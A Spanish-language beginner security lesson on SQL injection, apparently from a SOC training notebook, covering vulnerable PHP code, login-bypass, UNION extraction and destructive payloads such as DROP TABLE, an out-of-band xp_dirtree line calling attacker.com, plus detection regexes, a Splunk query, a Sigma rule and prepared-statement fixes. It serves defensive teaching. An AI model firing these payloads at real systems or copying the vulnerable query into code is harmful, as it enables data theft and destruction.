---
created: 2025-01-01
type: lesson
module: 05-Tipos-Ataques
lesson: 8
status: not-started
difficulty: beginner
tags:
  - concepto
  - ataques
  - sqli
  - web
---

# SQL Injection

## Resumen

> [!abstract] En una frase
> SQL Injection es una vulnerabilidad donde un atacante inserta codigo SQL malicioso en inputs de una aplicacion, permitiendo leer, modificar o eliminar datos de la base de datos.

---

## Concepto

### Codigo Vulnerable

```php
// PHP vulnerable
$user = $_POST['username'];
$pass = $_POST['password'];

$query = "SELECT * FROM users WHERE username='$user' AND password='$pass'";
$result = mysqli_query($conn, $query);
```

### Explotacion

```
Input normal:
username: admin
password: password123

Query resultante:
SELECT * FROM users WHERE username='admin' AND password='password123'

Input malicioso:
username: admin' --
password: cualquiercosa

Query resultante:
SELECT * FROM users WHERE username='admin' --' AND password='cualquiercosa'
                                           ↑
                               Comenta el resto de la query

Resultado: Login como admin sin password!
```

---

## Tipos de SQL Injection

### In-Band (Clasica)

Resultado visible en respuesta:

```
Union-based:
' UNION SELECT username, password FROM users --

Error-based:
' AND 1=CONVERT(int, (SELECT TOP 1 table_name FROM information_schema.tables)) --
```

### Blind SQL Injection

No hay output visible, inferir por comportamiento:

```
Boolean-based:
' AND 1=1 --  (true - pagina normal)
' AND 1=2 --  (false - pagina diferente)

' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE id=1)='a' --

Time-based:
' AND IF(1=1, SLEEP(5), 0) --
Si demora 5 segundos = condicion verdadera
```

### Out-of-Band

Exfiltrar datos por canal alternativo:

```
'; EXEC xp_dirtree '\\attacker.com\share' --
Hace que servidor SQL conecte a atacante
```

---

## Payloads Comunes

### Bypass de Login

```sql
' OR '1'='1' --
' OR 1=1 --
admin' --
' OR ''='
' OR 1=1#
') OR ('1'='1
```

### Extraccion de Datos

```sql
-- Enumerar tablas (MySQL)
' UNION SELECT table_name, NULL FROM information_schema.tables --

-- Enumerar columnas
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users' --

-- Extraer datos
' UNION SELECT username, password FROM users --
```

### Manipulacion

```sql
-- Insertar usuario
'; INSERT INTO users (username, password) VALUES ('hacker', 'pass123'); --

-- Modificar datos
'; UPDATE users SET password='hacked' WHERE username='admin'; --

-- Eliminar
'; DROP TABLE users; --
```

---

## Deteccion en Logs

### Patrones Sospechosos

```
Buscar en logs de WAF/web:
- ' OR '1'='1
- UNION SELECT
- INFORMATION_SCHEMA
- xp_cmdshell
- LOAD_FILE
- INTO OUTFILE
- SLEEP(
- BENCHMARK(
- Comentarios: -- , #, /**/
```

### Regex para Deteccion

```regex
# Union-based
(?i)union.+select

# Comentarios SQL
(--|#|\/\*|\*\/)

# Funciones peligrosas
(?i)(sleep|benchmark|load_file|into\s+outfile)

# Tautologias
('|")\s*or\s+('|")?\d+('|")?\s*=\s*('|")?\d+
```

### SIEM Query (Splunk)

```
index=web sourcetype=access_log
| regex _raw="(?i)(union.*select|sleep\(|benchmark\(|'.*or.*'|--)"
| stats count by src_ip, uri
```

---

## Mitigacion

### Prepared Statements (Mejor Opcion)

```php
// PHP con PDO
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->execute([$username, $password]);
```

```python
# Python
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s",
               (username, password))
```

### Otras Defensas

```
1. Input Validation
   - Whitelist caracteres permitidos
   - Escapar caracteres especiales

2. Web Application Firewall (WAF)
   - Bloquea payloads conocidos
   - No es solucion completa

3. Least Privilege en DB
   - Cuenta de app sin permisos de DROP/CREATE
   - Separar cuentas read-only

4. Error Handling
   - No mostrar errores SQL al usuario
   - Logs internos, mensaje generico externo
```

---

## Herramientas de Prueba

> [!note] Uso Autorizado
> Solo en sistemas propios o con autorizacion explicita.

```
sqlmap:
- Automatiza deteccion y explotacion
- Soporta multiples bases de datos

Burp Suite:
- Intruder para fuzzing de parametros
- Scanner automatico

OWASP ZAP:
- Scanner de vulnerabilidades web
- Gratuito y open source
```

---

## Relevancia SOC

### Indicadores de Ataque

```
✓ Caracteres especiales en parametros: ' " ; -- #
✓ Keywords SQL: UNION, SELECT, INSERT, DROP
✓ Errores SQL en respuestas
✓ Tiempos de respuesta anormales (time-based)
✓ Muchas requests con variaciones de payload
```

### Respuesta

```
1. Bloquear IP del atacante
2. Revisar logs para alcance
3. Verificar si hubo exfiltracion
4. Notificar a equipo de desarrollo
5. Implementar parche/mitigacion
6. Monitorear por reincidencia
```

### MITRE ATT&CK

```
T1190 - Exploit Public-Facing Application

Puede llevar a:
- T1078 - Valid Accounts (robo de creds)
- T1005 - Data from Local System
- T1059 - Command Execution (xp_cmdshell)
```

### Reglas de Deteccion

```yaml
# Sigma rule para SQLi
title: SQL Injection Attempt
logsource:
    category: webserver
detection:
    selection:
        cs-uri-query|contains:
            - "UNION SELECT"
            - "' OR '"
            - "1=1"
            - "INFORMATION_SCHEMA"
            - "xp_cmdshell"
    condition: selection
level: high
```

---

## Preguntas de Repaso

1. **Que es SQL Injection y por que ocurre?**
2. **Cual es la mejor defensa contra SQLi?**
3. **Como detectas un intento de SQLi en los logs?**

